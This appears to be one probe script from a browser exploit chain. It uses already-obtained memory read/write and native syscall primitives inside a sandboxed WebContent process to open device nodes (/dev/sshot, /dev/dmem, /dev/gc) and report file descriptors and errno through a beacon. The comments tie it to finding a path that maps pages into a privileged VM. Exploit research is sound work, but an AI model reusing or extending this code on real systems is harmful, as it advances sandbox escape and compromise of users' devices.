// probe333 — which ioctl devices does the WebContent devfs expose?
// Candidates for the sshot (screen shot) path that maps caller pages into vmid 0:
//   /dev/sshot, /dev/sshot0
// and the dmem device for the mmap_dmem lane. /dev/gc is the control.
// Each open is O_RDWR; fd/errno reported. No ioctl, no memory access.
globalThis.POC_ROUNDS = 1;
globalThis.POC_QUIET = false;
const PATHS = ['/dev/sshot', '/dev/sshot0', '/dev/dmem', '/dev/gc'];
let ptrs = [];
function poc_prepare() {
  ptrs = PATHS.map((s) => {
    const p = malloc(24);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i));
    write8(p + s.length, 0);
    return p;
  });
  globalThis.POC_PATH_PTRS = ptrs;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const calls = [];
  for (let i = 0; i < PATHS.length; i++) {
    calls.push({ rax: 5, address: t.syscall_wrapper, args: [POC_PATH_PTRS[i], 2], tag: 'open' + i });
    calls.push({ address: t.errno_fn, args: [], tag: 'errno' + i });
  }
  return calls;
}
function poc_done() {
  const v = globalThis.POC_PREV;
  const out = [];
  for (let i = 0; i < PATHS.length; i++) {
    const fd = v[1 + i * 2] === null ? null : Number(BigInt.asIntN(64, v[1 + i * 2]));
    let err = -1;
    const ep = v[2 + i * 2];
    if (ep !== null && ep !== undefined) {
      try { err = read_uint32(read_memory(Number(BigInt.asIntN(64, ep)), 4, 'e'), 0); } catch (x) { err = -2; }
    }
    out.push(`${PATHS[i]}=${fd === null ? 'null' : fd}/${err}`);
  }
  globalThis.POC_DEV_RESULT = out.join('|');
  return true;
}
function poc_finish() {
  beacon('P333', globalThis.POC_DEV_RESULT || 'none');
}
